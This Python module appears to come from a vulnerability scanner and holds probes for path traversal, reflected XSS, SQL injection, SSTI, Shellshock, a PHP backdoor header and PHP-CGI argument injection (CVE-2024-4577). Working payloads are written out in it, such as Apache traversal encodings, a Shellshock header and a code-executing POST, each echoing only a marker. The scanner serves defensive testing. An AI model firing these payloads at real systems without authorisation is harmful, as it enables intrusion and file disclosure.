import json as _json
import re as _re
import http.client
import ssl
import hashlib
import secrets
import requests
from html.parser import HTMLParser
from types import SimpleNamespace
from urllib.parse import quote, urlencode

from ...findings import AffectedAsset, Evidence, Finding, Severity, probe_result, probe_error
from ...graybox.probes.sqli import (
  DBMS_ERRORS, SCAN_TIME_ALLOWANCE, SQLI_STRIP, TIME_DELAY, _signature, dbms_from_text, detect_sqli,
)
from .route_crawl import finish_coverage, label, plan_candidates, web_caps
from ...cve_db import HINT_SPRING_FRAMEWORK, HINT_STRUTS2, probe_cve_fields
from ..response_fingerprint import sanitize_excerpt
from ... import cvss_vectors as V
from ..probe_registry import register_probe, CATEGORY_WEB_TEST
from .discovery import web_base_url, web_scheme  # RM-165: https wherever the fingerprint saw TLS
from ...data_minimisation import title_value  # RM-164: target values in titles, minimised under roe_strict


# Top-level keys a Spring Boot Actuator response carries, per endpoint.
_ACTUATOR_KEYS = frozenset({
  "_links", "propertySources", "activeProfiles", "beans", "contexts",
  "mappings", "dispatcherServlets",
})
_ACTUATOR_HEALTH_STATES = frozenset({"UP", "DOWN", "OUT_OF_SERVICE", "UNKNOWN"})


_JAVA_MARKERS = ("jsessionid", "whitelabel error page", "apache tomcat", "apache-coyote",
                 "org.springframework")


_BOOT_ERROR_KEYS = frozenset({"timestamp", "status", "error", "path"})


def _java_marker(*resps):
  """Name of the first Java/Spring marker seen in the responses, else None.

  Markers: JSESSIONID, Whitelabel page, Tomcat/Spring fingerprint, or the Spring
  Boot JSON error body (a parsed object holding timestamp, status, error and path).
  """
  for resp in resps:
    seen = (" ".join(str(v) for v in (getattr(resp, "headers", None) or {}).values()) + " " + str(resp.text)).lower()
    for m in _JAVA_MARKERS:
      if m in seen:
        return m
    try:
      data = _json.loads(resp.text)
    except (TypeError, ValueError):
      continue
    if isinstance(data, dict) and _BOOT_ERROR_KEYS <= data.keys():
      return "spring_boot_json_error"
  return None


def _has_java_evidence(*resps):
  """True when a response shows Java/Spring evidence (see `_java_marker`)."""
  return _java_marker(*resps) is not None


def _looks_like_actuator_body(text):
  """True for a JSON object shaped like a Spring Actuator or Jolokia response.

  Used only on a catch-all host, where a 200 with `{` in the first bytes is
  not product validation (RM-086 item 1). Elsewhere the looser check stands.
  """
  try:
    data = _json.loads(text)
  except Exception:
    return False
  if not isinstance(data, dict):
    return False
  if _ACTUATOR_KEYS & set(data):
    return True
  if str(data.get("status", "")).upper() in _ACTUATOR_HEALTH_STATES:
    return True
  return "request" in data and "value" in data  # Jolokia envelope


def _shows_spring(resp):
  """True when a response names Spring (RM-166 I-276): `X-Application-Context`, the Whitelabel page, an actuator body or
  the Spring Boot JSON error. JSESSIONID or Tomcat alone is Java, not Spring."""
  text = str(resp.text)
  if "Whitelabel Error Page" in text or any(str(k).lower() == "x-application-context" for k in resp.headers or {}):
    return True
  try:
    data = _json.loads(text)
  except (TypeError, ValueError):
    return False
  return isinstance(data, dict) and (_BOOT_ERROR_KEYS <= data.keys() or bool(_ACTUATOR_KEYS & data.keys()))


def _traversal_evidence(url, text, needles):
  """The response excerpt behind a traversal finding.

  The finding used to assert "body contains markers" and show none of it. The
  window starts at the line holding the first marker because `sanitize_excerpt`
  keeps only the first 512 bytes, and the marker can sit deep in a page. A line
  boundary, not a fixed lead: a fixed lead could cut a `password=` key off an
  earlier line while keeping its value, and redaction is key-anchored. Redaction
  runs before truncation inside `sanitize_excerpt`. No content-type gate: the
  marker already matched in the decoded text, and a file served as
  octet-stream is exactly the case worth showing. The URL goes in the caption
  because a non-empty `evidence_items` stops the flat walk forwarding the
  legacy `evidence` string.
  """
  positions = [text.find(n) for n in needles if n in text]
  start = text.rfind("\n", 0, min(positions)) + 1 if positions else 0
  snippet = sanitize_excerpt(text[start:])
  if not snippet:
    return ()
  return (Evidence(kind="request_response", caption=f"GET {url}", snippet=snippet),)

def _raw_path_get(scheme, host, port, path, timeout):
  """GET `path` with the request line sent byte for byte (curl `--path-as-is`).

  `requests` normalises `/a/../b` and `.%2e` before sending, so a traversal payload never reaches the
  server as written. `http.client` writes the path it is given. Returns an object with `status_code` and
  `text`; raises on a network error.
  """
  if scheme == "https":
    conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=ssl._create_unverified_context())
  else:
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
  try:
    conn.request("GET", path, headers={"User-Agent": "RedMesh", "Connection": "close"})
    resp = conn.getresponse()
    return SimpleNamespace(status_code=resp.status, text=resp.read(65536).decode("utf-8", "replace"))
  finally:
    conn.close()


MAX_INJECTION_BODY_BYTES = 1024 * 1024  # largest injection response body kept; more is truncated
MAX_PARAM = 64    # chars of a target-controlled parameter name kept in a finding
MAX_PATH = 200    # chars of a target-controlled route path kept in a finding
_SQLI_GUESSED_PARAMS = ("id", "page", "q", "user", "item", "cat")
_XSS_GUESSED_PARAMS = ("q", "search", "id", "name", "page", "input", "text")
_ANSWERS_ANY = ("The endpoint answers any parameter name the same way (a random parameter name "
                "reproduced it): possible catch-all or honeypot.")
_CONTROL_FAILED = "The control request under a random parameter name could not run, so the hit is unconfirmed."
# Elements whose content is not parsed as markup: a marker tag inside one is no injection.
_RAW_TEXT_TAGS = frozenset({"textarea", "title", "noscript", "xmp", "plaintext", "iframe", "noembed"})


def _request_url(base_url, path, param, value):
  return f"{base_url}{path}?{urlencode({param: value})}"


def _injection_get(url, timeout, params=None):
  """One injection GET: no redirects, body read in chunks and kept up to MAX_INJECTION_BODY_BYTES."""
  resp = requests.get(url, params=params, timeout=timeout, verify=False,
                      allow_redirects=False, stream=True)
  if isinstance(resp, requests.Response):
    body = b""
    for chunk in resp.iter_content(65536):
      body += chunk
      if len(body) >= MAX_INJECTION_BODY_BYTES:
        break
    resp._content, resp._content_consumed = body[:MAX_INJECTION_BODY_BYTES], True
    resp.close()
  return resp


def _stopped(worker):
  event = getattr(worker, "stop_event", None)
  return bool(event is not None and event.is_set())


def _stop_run(coverage, candidates, reason):
  """List the candidates not run, with why."""
  coverage["not_tested"] += [label(c) for c in candidates]
  coverage["not_tested_reason"] = "; ".join(filter(None, (coverage["not_tested_reason"], reason)))


def _control_name():
  return "rm" + secrets.token_hex(4)


def _cut(text, limit):
  """A target-controlled name, cut for a finding (the request keeps the full text)."""
  return text if text is None or len(text) <= limit else text[:limit] + "..."


def _asset(target, port, path, param):
  return (AffectedAsset(host=target, port=port, url=path, parameter=param, method="GET"),)


class _MarkerParser(HTMLParser):
  """Sees whether a start tag named `marker` appears outside raw-text elements."""

  def __init__(self, marker):
    super().__init__(convert_charrefs=True)
    self.marker, self.open, self.parsed = marker, [], False

  def handle_starttag(self, tag, attrs):
    if tag == self.marker:
      self.parsed = self.parsed or not self.open
    elif tag in _RAW_TEXT_TAGS:
      self.open.append(tag)

  def handle_endtag(self, tag):
    if tag in self.open:
      del self.open[len(self.open) - 1 - self.open[::-1].index(tag):]


def _xss_payload(seed=None):
  """(marker tag name, payload); the payload ends a script and an attribute first.

  A reported request passes `seed` (base URL, path, parameter) so the marker, which lands in the
  finding's evidence, is the same every scan and the finding keeps its identity. A control request
  passes none: its marker is random and never reported.
  """
  marker = "rmx" + (hashlib.sha1("|".join(seed).encode()).hexdigest()[:8] if seed else secrets.token_hex(4))
  return marker, f"'\"></script><{marker}>"


def _xss_verdict(resp, marker, payload):
  """(confidence, context) for one reflected marker: firm when HTML and the tag parses, tentative on
  a raw echo that does not, (None, "") when nothing or only an escaped form came back."""
  text = resp.text if isinstance(getattr(resp, "text", None), str) else ""
  parser = _MarkerParser(marker)
  try:
    parser.feed(text)
    parser.close()
  except Exception:
    pass
  at = text.find(payload)
  head = text[:at] if at >= 0 else ""
  if at < 0:
    context = "unknown"
  elif head.lower().rfind("<script") > head.lower().rfind("</script"):
    context = "script"
  else:
    context = "attribute" if head.rfind("<") > head.rfind(">") else "text"
  content_type = str((getattr(resp, "headers", None) or {}).get("Content-Type", "")).lower()
  if parser.parsed and "html" in content_type:
    return "firm", context
  if at >= 0 or f"<{marker}>" in text:
    return "tentative", context
  return None, ""


def _xss_control_note(fetch):
  """"" when the marker does not parse under a random parameter name; else the finding's caveat."""
  marker, payload = _xss_payload()
  try:
    confidence, _ = _xss_verdict(fetch(_control_name(), payload), marker, payload)
  except Exception:
    return _CONTROL_FAILED
  return _ANSWERS_ANY if confidence == "firm" else ""


def _xss_finding(worker, target, port, base_url, path, param, confidence, context, resp, payload, note):
  path, param = _cut(path, MAX_PATH), _cut(param, MAX_PARAM)
  url = _request_url(base_url, path, param, payload) if param else f"{base_url}/{payload}"
  where = f"?{param}= parameter" if param else "URL path"
  parsed = "parsed as a tag" if confidence == "firm" or note else "echoed raw but not parsed as a tag"
  return Finding(
    severity=Severity.HIGH,
    cvss_vector=V.XSS_REFLECTED,
    # A discovered parameter name is target content (RM-164).
    title=(f"Reflected XSS via ?{title_value(worker, param, 'key')}= parameter" if param else "Reflected XSS via URL path"),
    description=f"A marker payload sent in the {where} came back {parsed} ({context} context)."
                + (f" {note}" if note else ""),
    evidence=f"URL: {url}; marker {parsed}, context {context}",
    evidence_items=_traversal_evidence(url, getattr(resp, "text", "") or "", (payload,)),
    remediation=f"HTML-encode the '{param}' parameter in output." if param
                else "Encode output; implement Content-Security-Policy.",
    owasp_id="A03:2021",
    cwe_id="CWE-79",
    confidence=confidence,
    affected_assets=_asset(target, port, path, param),
  )


def _sqli_control_note(hit, fetch):
  """"" when a random parameter name does not reproduce an error or boolean hit; else the caveat.

  `fetch(name, value)` sends under a name. One random name serves the whole control. Error: the same
  DBMS error. Boolean: the base value, TRUE and FALSE sent under it show the hit's own pattern (TRUE
  like the base, FALSE not), i.e. the endpoint reacts to any parameter; a page that only echoes its
  query string does not. A control that raises leaves the hit unconfirmed.
  """
  name = _control_name()
  try:
    if hit["technique"] == "error":
      reproduced = dbms_from_text(fetch(name, hit["payload_true"]).text) == hit["dbms"]
    else:
      base = _signature(fetch(name, "1"), SQLI_STRIP, "1")
      reproduced = (_signature(fetch(name, hit["payload_true"]), SQLI_STRIP, "1") == base
                    and _signature(fetch(name, hit["payload_false"]), SQLI_STRIP, "1") != base)
  except Exception:
    return _CONTROL_FAILED
  return _ANSWERS_ANY if reproduced else ""


def _sqli_finding(worker, target, port, base_url, cand, hit, note):
  technique, param, path = hit["technique"], _cut(cand.param, MAX_PARAM), _cut(cand.path, MAX_PATH)
  url = _request_url(base_url, path, param, hit["payload_true"])
  text = getattr(hit.get("response"), "text", "") or ""
  match = DBMS_ERRORS[hit["dbms"]].search(text) if technique == "error" and hit["dbms"] in DBMS_ERRORS else None
  how = {
    "error": f"A quote payload produced a {hit['dbms']} error that the baseline request did not show.",
    "boolean": "A TRUE condition matched the baseline and a FALSE condition changed the response, twice.",
    "time": f"A {hit['dbms']} sleep payload delayed the response twice while a benign control stayed at baseline.",
  }[technique]
  return Finding(
    severity=Severity.HIGH,
    cvss_vector=V.INJECTION_DATA_ACCESS,
    title=f"SQL injection ({technique}-based) via ?{title_value(worker, param, 'key')}=",  # a discovered name (RM-164)
    description=f"{how} Parameter '{param}' on {path}." + (f" {note}" if note else ""),
    evidence=f"URL: {url}; payload {hit['payload_true']!r}"
             + (f", false payload {hit['payload_false']!r}" if hit["payload_false"] else ""),
    evidence_items=_traversal_evidence(url, text, (match.group(0),) if match else ()),
    remediation=f"Use parameterized queries for '{param}'.",
    owasp_id="A03:2021",
    cwe_id="CWE-89",
    confidence="tentative" if note else hit["confidence"],
    affected_assets=_asset(target, port, path, param),
  )


class _WebInjectionMixin:
  """
  Non-destructive probes for path traversal, reflected XSS,
  and SQL injection (OWASP WSTG-INPV).
  """

  @register_probe(
    display_name="Path traversal",
    description="Test parameter values with ../../../etc/passwd-style payloads.",
    category=CATEGORY_WEB_TEST,
    default_cwe=(22, 23),
    default_owasp=("A01:2021",),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
  )
  def _web_test_path_traversal(self, target, port):
    """
    Attempt path traversal via URL path and query parameters with encoding variants.

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      Web port to probe.

    Returns
    -------
    dict
      Structured findings.
    """
    findings_list = []
    request_errors = []
    scheme = web_scheme(self, port)
    base_url = web_base_url(target, port, scheme)

    unix_needles = ("root:x:", "root:*:", "daemon:")
    win_needles = ("[boot loader]", "[operating systems]", "[fonts]")

    # --- 1. Path-based traversal ---
    # (path, needles, CVE the payload proves). Sent unnormalised: see `_raw_path_get`.
    path_payloads = [
      ("/../../../../etc/passwd", unix_needles, None),
      ("/..%2f..%2f..%2f..%2fetc/passwd", unix_needles, None),
      ("/....//....//....//....//etc/passwd", unix_needles, None),
      ("/../../../../windows/win.ini", win_needles, None),
      # Apache 2.4.49 (CVE-2021-41773) decodes `%2e` after the dot-segment check.
      ("/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd", unix_needles, "CVE-2021-41773"),
      # Apache 2.4.50 (CVE-2021-42013) decodes a double-encoded `%%32%65`.
      ("/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd", unix_needles, "CVE-2021-42013"),
    ]
    for payload_path, needles, cve_id in path_payloads:
      if len(findings_list) >= 3:
        break
      try:
        url = base_url.rstrip("/") + payload_path
        resp = _raw_path_get(scheme, target, port, payload_path, self._target_timeout(2))
        if not any(n in resp.text for n in needles):
          continue
        is_unix = needles is unix_needles
        findings_list.append(Finding(
          severity=Severity.CRITICAL if cve_id else Severity.HIGH,
          cvss_vector=V.SENSITIVE_DATA_EXPOSED,
          title=(f"{cve_id}: Apache path traversal reads /etc/passwd" if cve_id
                 else "Path traversal: /etc/passwd via path" if is_unix else "Path traversal: win.ini via path"),
          description=("Server returned /etc/passwd content through an unnormalised, encoded path "
                       "(read-only GET, nothing executed)." if cve_id else
                       "Server returned /etc/passwd content via path traversal." if is_unix else
                       "Server returned Windows system file content."),
          evidence=f"URL: {url}, body contains {'passwd' if is_unix else 'win.ini'} markers",
          evidence_items=_traversal_evidence(url, resp.text, needles),
          remediation=("Upgrade Apache httpd to 2.4.51 or later." if cve_id
                       else "Sanitize path components; use a web application firewall."),
          owasp_id="A01:2021",
          cwe_id="CWE-22",
          confidence="certain",
          **({"cve": (cve_id,), **probe_cve_fields(cve_id)} if cve_id else {}),
        ))
        break
      except Exception as exc:
        self.P(f"Path traversal request failed on {target}:{port}: {exc}", color='y')
        request_errors.append(f"{payload_path}: {type(exc).__name__}: {exc}")

    # --- 2. Query parameter traversal ---
    params = ["file", "path", "page", "doc", "template", "include", "name"]
    payloads_qs = [
      ("../../../../etc/passwd", unix_needles),
      ("..%2f..%2f..%2f..%2fetc/passwd", unix_needles),
      ("..%252f..%252f..%252f..%252fetc/passwd", unix_needles),  # double-encoded
      ("..\\..\\..\\..\\windows\\win.ini", win_needles),
    ]
    for param in params:
      if len(findings_list) >= 3:
        break
      for payload, needles in payloads_qs:
        try:
          url = f"{base_url}?{param}={payload}"
          resp = requests.get(url, timeout=self._target_timeout(2), verify=False)
          if any(n in resp.text for n in needles):
            findings_list.append(Finding(
              severity=Severity.HIGH,
              cvss_vector=V.SENSITIVE_DATA_EXPOSED,
              title=f"Path traversal via ?{param}= parameter",
              description=f"Parameter '{param}' allows reading system files.",
              evidence=f"URL: {url}",
              evidence_items=_traversal_evidence(url, resp.text, needles),
              remediation=f"Validate and sanitize the '{param}' parameter.",
              owasp_id="A01:2021",
              cwe_id="CWE-22",
              confidence="certain",
              affected_assets=_asset(target, port, "/", param),
            ))
            break
        except Exception:
          pass

    return probe_result(
      raw_data={"request_errors": request_errors} if request_errors else None, findings=findings_list)


  @register_probe(
    display_name="Reflected XSS",
    description="Reflect-back XSS detection on discovered GET parameters, with an HTML context check.",
    category=CATEGORY_WEB_TEST,
    default_cwe=(79,),
    default_owasp=("A03:2021",),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
  )
  def _web_test_xss(self, target, port):
    """
    Probe reflected XSS on the URL path and on GET parameters found by the shared crawl.

    One marker payload per request, derived from the base URL, path and parameter (stable across
    scans). Firm needs the response to be HTML and its parser to see a start tag named by the marker
    outside raw-text elements; a raw echo without that is tentative; an escaped echo is no finding. A firm hit is repeated under a random parameter name: if that parses
    too, the endpoint answers any parameter and the hit is tentative.

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      Web port to probe.

    Returns
    -------
    dict
      Structured findings; `coverage` names what was not tested.
    """
    findings_list = []
    base_url = web_base_url(target, port, web_scheme(self, port))  # RM-165: https wherever the fingerprint saw TLS
    timeout = self._target_timeout(3)
    candidates, coverage = plan_candidates(self, base_url, _XSS_GUESSED_PARAMS)

    # --- 1. Path injection (one request) ---
    marker, payload = _xss_payload((base_url, "/", ""))
    url = base_url.rstrip("/") + f"/{payload}"
    try:
      resp = _injection_get(url, timeout)
      confidence, context = _xss_verdict(resp, marker, payload)
      note = ""
      if confidence == "firm" and self._host_is_catch_all(base_url):
        confidence, note = "tentative", "The host answers 200 to random paths, so the echo may come from a catch-all page."
      if confidence:
        # The asset names the root, not the payload path, so the identity does not depend on the marker.
        findings_list.append(_xss_finding(
          self, target, port, base_url, "/", None, confidence, context, resp, payload, note))
    except Exception:
      pass

    # --- 2. Query parameter injection ---
    for i, cand in enumerate(candidates):
      if _stopped(self):
        _stop_run(coverage, candidates[i:], "stopped")
        coverage["candidates_tested"] = i
        break
      def fetch(param, value, path=cand.path):
        return _injection_get(base_url + path, timeout, {param: value})
      marker, payload = _xss_payload((base_url, cand.path, cand.param))
      try:
        resp = fetch(cand.param, payload)
        confidence, context = _xss_verdict(resp, marker, payload)
        if not confidence:
          continue
        note = ""
        if confidence == "firm":
          note = _xss_control_note(fetch)
          if note:
            confidence = "tentative"
        findings_list.append(_xss_finding(
          self, target, port, base_url, cand.path, cand.param, confidence, context, resp, payload, note))
      except Exception as exc:
        coverage["inconclusive"][label(cand)] = type(exc).__name__

    return probe_result(raw_data={"coverage": finish_coverage(coverage)}, findings=findings_list)

  @register_probe(
    display_name="SQL injection",
    description="Error-based + boolean-based + time-based SQLi probes against discovered GET parameters.",
    category=CATEGORY_WEB_TEST,
    default_cwe=(89,),
    default_owasp=("A03:2021",),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
  )
  def _web_test_sql_injection(self, target, port):
    """
    SQL injection on GET parameters found by the shared crawl: error, boolean and time techniques.

    The decision logic is the graybox `detect_sqli` (baseline, stability, repeat, control), so a bare
    keyword in a page is no finding. An error or boolean hit is repeated under a random parameter name:
    if that reproduces it, the endpoint answers any parameter and the hit is tentative. One request
    cap per port (`sqli_requests_per_port`) bounds the run; later candidates go into `coverage`.

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      Web port to probe.

    Returns
    -------
    dict
      Structured findings; `coverage` names what was not tested.
    """
    findings_list = []
    base_url = web_base_url(target, port, web_scheme(self, port))  # RM-165: https wherever the fingerprint saw TLS
    candidates, coverage = plan_candidates(self, base_url, _SQLI_GUESSED_PARAMS)
    timeout = self._target_timeout(3) + TIME_DELAY + 1  # the time technique needs room to fire
    left = self.__dict__.setdefault("_web_sqli_time_left", {"s": SCAN_TIME_ALLOWANCE})
    cap = {"left": web_caps(self)["sqli_requests_per_port"]}
    tested = 0

    def fetch(path, param, value):
      return _injection_get(base_url + path, timeout, {param: value})

    for i, cand in enumerate(candidates):
      if _stopped(self):
        _stop_run(coverage, candidates[i:], "stopped")
        break
      if left["s"] < TIME_DELAY:  # the shared time allowance is spent: detect_sqli skips its time technique
        coverage["time_skipped"].append(label(cand))
      # RM-164: no sleep payload under roe_strict, as in the graybox probe.
      res = detect_sqli(lambda v: fetch(cand.path, cand.param, v), time_left=left, cap=cap,
                        allow_time=not getattr(self, "roe_strict", False))
      outcome = res["outcome"]
      if outcome in ("capped", "rate_limited"):
        coverage["inconclusive"][label(cand)] = outcome
        _stop_run(coverage, candidates[i + 1:], "request_cap" if outcome == "capped" else "rate_limited")
        break
      tested += 1
      if outcome == "hit":
        note = ""
        if res["technique"] in ("error", "boolean"):
          note = _sqli_control_note(res, lambda n, v: fetch(cand.path, n, v))
        findings_list.append(_sqli_finding(self, target, port, base_url, cand, res, note))
      elif outcome != "clean":
        coverage["inconclusive"][label(cand)] = outcome
    coverage["candidates_tested"] = tested
    coverage["sqli_requests_left"] = cap["left"]
    coverage["sqli_time_allowance_s"] = {"allowance": SCAN_TIME_ALLOWANCE, "left": round(left["s"], 1)}

    return probe_result(raw_data={"coverage": finish_coverage(coverage)}, findings=findings_list)


  # ── SSTI (Server-Side Template Injection) ────────────────────────────

  @register_probe(
    display_name="Server-Side Template Injection (SSTI)",
    description="Detect SSTI in Jinja2/Twig/Freemarker/Velocity etc. via arithmetic payloads.",
    category=CATEGORY_WEB_TEST,
    default_cwe=(94, 1336),
    default_owasp=("A03:2021",),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
  )
  def _web_test_ssti(self, target, port):
    """
    Probe for Server-Side Template Injection via safe math expressions.

    Tests ``{{7*7}}`` (Jinja2/Twig), ``{{7*'7'}}`` (Jinja2 string mult),
    ``${7*7}`` (Freemarker/Mako) across common parameter names and URL path.
    Detection: response contains the *evaluated* result but NOT the raw payload
    (which would indicate XSS reflection, not template evaluation).

    Parameters
    ----------
    target : str
    port : int

    Returns
    -------
    dict
    """
    findings_list = []
    scheme = web_scheme(self, port)
    base_url = web_base_url(target, port, scheme)

    ssti_payloads = [
      ("{{71*73}}", "5183", "Jinja2/Twig"),
      ("{{7*'7'}}", "7777777", "Jinja2"),
      ("${79*67}", "5293", "Freemarker/Mako"),
      ("<%= 71*73 %>", "5183", "ERB/EJS"),
    ]
    params = ["name", "q", "search", "input", "text", "template", "page", "id"]

    # Baseline: fetch the page without payloads to filter false positives
    # (e.g. "49" naturally appears in many pages)
    baseline_text = ""
    try:
      baseline_resp = requests.get(base_url, timeout=self._target_timeout(3), verify=False)
      baseline_text = baseline_resp.text
    except Exception:
      pass

    # --- 1. Query parameter injection ---
    for param in params:
      if len(findings_list) >= 2:
        break
      for payload, expected, engine in ssti_payloads:
        # Skip if expected result already exists in baseline page
        if expected in baseline_text:
          continue
        try:
          # For short expected values (e.g. "49"), bracket the payload with
          # two control requests to catch incrementing counters/timestamps
          if len(expected) <= 3:
            ctrl1 = requests.get(f"{base_url}?{param}=harmless1", timeout=self._target_timeout(3), verify=False)
          url = f"{base_url}?{param}={quote(payload)}"
          resp = requests.get(url, timeout=self._target_timeout(3), verify=False)
          if expected in resp.text and payload not in resp.text:
            if len(expected) <= 3:
              ctrl2 = requests.get(f"{base_url}?{param}=harmless2", timeout=self._target_timeout(3), verify=False)
              if expected in ctrl1.text or expected in ctrl2.text:
                continue
            findings_list.append(Finding(
              severity=Severity.CRITICAL,
              title=f"SSTI ({engine}) via ?{param}= parameter",
              description=f"Template expression '{payload}' was evaluated server-side "
                          f"to '{expected}', confirming {engine} SSTI. "
                          "This leads to Remote Code Execution.",
              evidence=f"URL: {url}, response contains '{expected}' but not raw payload",
              remediation="Never pass user input directly into template rendering. "
                          "Use sandboxed template environments.",
              owasp_id="A03:2021",
              cwe_id="CWE-1336",
              confidence="certain",
              affected_assets=_asset(target, port, "/", param),
            ))
            break
        except Exception:
          pass

    # --- 2. Path-based injection ---
    if not findings_list:
      for payload, expected, engine in ssti_payloads[:2]:
        if expected in baseline_text:
          continue
        try:
          url = base_url.rstrip("/") + "/" + quote(payload)
          resp = requests.get(url, timeout=self._target_timeout(3), verify=False)
          if expected in resp.text and payload not in resp.text:
            findings_list.append(Finding(
              severity=Severity.CRITICAL,
              title=f"SSTI ({engine}) via URL path",
              description=f"Template expression '{payload}' evaluated in URL path.",
              evidence=f"URL: {url}, response contains '{expected}'",
              remediation="Never pass user input directly into template rendering.",
              owasp_id="A03:2021",
              cwe_id="CWE-1336",
              confidence="certain",
            ))
            break
        except Exception:
          pass

    return probe_result(findings=findings_list)


  # ── Shellshock (CVE-2014-6271) ──────────────────────────────────────

  @register_probe(
    display_name="Shellshock (CVE-2014-6271)",
    description="Probe Bash-via-CGI vulnerability via crafted User-Agent / Referer headers.",
    category=CATEGORY_WEB_TEST,
    default_cwe=(78,),
    default_owasp=("A03:2021", "A06:2021"),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
  )
  def _web_test_shellshock(self, target, port):
    """
    Test for CVE-2014-6271 (Shellshock) by sending bash function definitions
    in HTTP headers to potential CGI endpoints.

    Safe detection: uses echo-based payload that produces a unique marker
    in the response body if bash evaluates the injected function.

    Parameters
    ----------
    target : str
    port : int

    Returns
    -------
    dict
    """
    findings_list = []
    scheme = web_scheme(self, port)
    base_url = web_base_url(target, port, scheme)

    marker = "REDMESH_SHELLSHOCK_DETECT"
    shellshock_payload = f'() {{ :; }}; echo; echo {marker}'

    cgi_paths = [
      "/cgi-bin/test.cgi",
      "/cgi-bin/status",
      "/cgi-bin/test",
      "/cgi-bin/test-cgi",
      "/cgi-bin/printenv",
      "/cgi-bin/env.cgi",
      "/cgi-bin/",
      "/victim.cgi",
      "/safe.cgi",
    ]

    for cgi_path in cgi_paths:
      if findings_list:
        break
      url = base_url.rstrip("/") + cgi_path
      try:
        resp = requests.get(
          url,
          headers={
            "User-Agent": shellshock_payload,
            "Referer": shellshock_payload,
          },
          timeout=self._target_timeout(4),
          verify=False,
        )
        if marker in resp.text:
          findings_list.append(Finding(
            severity=Severity.CRITICAL,
            title=f"CVE-2014-6271: Shellshock RCE via {cgi_path}",
            cve=("CVE-2014-6271",),
            **probe_cve_fields("CVE-2014-6271"),
            description="Bash function injection via HTTP headers is evaluated "
                        "by the CGI handler, enabling unauthenticated Remote "
                        "Code Execution.",
            evidence=f"GET {url} with shellshock payload in User-Agent "
                     f"returned marker '{marker}' in response body.",
            remediation="Upgrade bash to a patched version (>= 4.3 patch 25); "
                        "remove unnecessary CGI scripts.",
            owasp_id="A06:2021",
            cwe_id="CWE-78",
            confidence="certain",
          ))
      except Exception:
        pass

    return probe_result(findings=findings_list)


  # ── PHP CGI argument injection + backdoor ───────────────────────────

  @register_probe(
    display_name="PHP-CGI argument injection (CVE-2012-1823)",
    description="Detect exposed php-cgi accepting query-string args (-d/--define).",
    category=CATEGORY_WEB_TEST,
    default_cwe=(78, 88),
    default_owasp=("A03:2021", "A06:2021"),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
  )
  def _web_test_php_cgi(self, target, port):
    """
    Test for PHP-CGI vulnerabilities:

    1. PHP 8.1.0-dev supply-chain backdoor (zerodium ``User-Agentt`` header).
    2. CVE-2024-4577: argument injection via soft-hyphen (``%AD``) bypass.
    3. PHP-CGI source disclosure via ``-s`` flag injection.

    Parameters
    ----------
    target : str
    port : int

    Returns
    -------
    dict
    """
    findings_list = []
    scheme = web_scheme(self, port)
    base_url = web_base_url(target, port, scheme)

    # --- 1. PHP 8.1.0-dev backdoor (User-Agentt header) ---
    try:
      resp = requests.get(
        base_url,
        headers={"User-Agentt": "zerodiumsystem('echo REDMESH_PHP_BACKDOOR');"},
        timeout=self._target_timeout(3),
        verify=False,
      )
      if "REDMESH_PHP_BACKDOOR" in resp.text:
        findings_list.append(Finding(
          severity=Severity.CRITICAL,
          title="PHP 8.1.0-dev backdoor: zerodiumsystem RCE",
          description="The PHP binary contains a supply-chain backdoor that "
                      "executes arbitrary code from the 'User-Agentt' (double-t) header. "
                      "This enables unauthenticated Remote Code Execution.",
          evidence=f"GET {base_url} with User-Agentt: zerodiumsystem(echo ...) "
                   "returned the echoed marker in response body.",
          remediation="Replace the PHP binary immediately — this is a "
                      "compromised build. Use an official PHP release.",
          owasp_id="A08:2021",
          cwe_id="CWE-506",
          confidence="certain",
        ))
    except Exception:
      pass

    # --- 2. CVE-2024-4577: PHP-CGI argument injection ---
    php_cgi_paths = ["/", "/index.php"]
    for path in php_cgi_paths:
      if any("CVE-2024-4577" in f.title for f in findings_list):
        break
      try:
        test_url = (
          base_url.rstrip("/") + path +
          "?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input"
        )
        resp = requests.post(
          test_url,
          data="<?php echo 'REDMESH_PHPCGI_TEST'; ?>",
          headers={"Content-Type": "application/x-www-form-urlencoded"},
          timeout=self._target_timeout(3),
          verify=False,
        )
        # Guard: auto_prepend_file output appears at the very start of the
        # response when truly executed.  Debug/error pages (e.g. Laravel
        # Ignition) may *reflect* the POST body deep in HTML, causing FP.
        if "REDMESH_PHPCGI_TEST" in resp.text[:500]:
          findings_list.append(Finding(
            severity=Severity.CRITICAL,
            title="CVE-2024-4577: PHP-CGI argument injection RCE",
            cve=("CVE-2024-4577",),
            **probe_cve_fields("CVE-2024-4577"),
            description="PHP-CGI accepts soft-hyphen (%AD) as argument separator, "
                        "allowing injection of -d flags to override configuration "
                        "and execute arbitrary PHP code.",
            evidence=f"POST {test_url} with PHP echo payload was executed.",
            remediation="Upgrade PHP; migrate from CGI to PHP-FPM; "
                        "add URL rewrite rules to block %AD sequences.",
            owasp_id="A06:2021",
            cwe_id="CWE-78",
            confidence="certain",
          ))
      except Exception:
        pass

    # --- 3. PHP-CGI source disclosure via -s flag ---
    if not findings_list:
      try:
        resp = requests.get(base_url + "/?%ADs", timeout=self._target_timeout(3), verify=False)
        if "<code>" in resp.text and "<?php" in resp.text:
          findings_list.append(Finding(
            severity=Severity.HIGH,
            cvss_vector=V.SENSITIVE_DATA_EXPOSED,
            title="CVE-2024-4577: PHP-CGI source code disclosure",
            cve=("CVE-2024-4577",),
            **probe_cve_fields("CVE-2024-4577"),
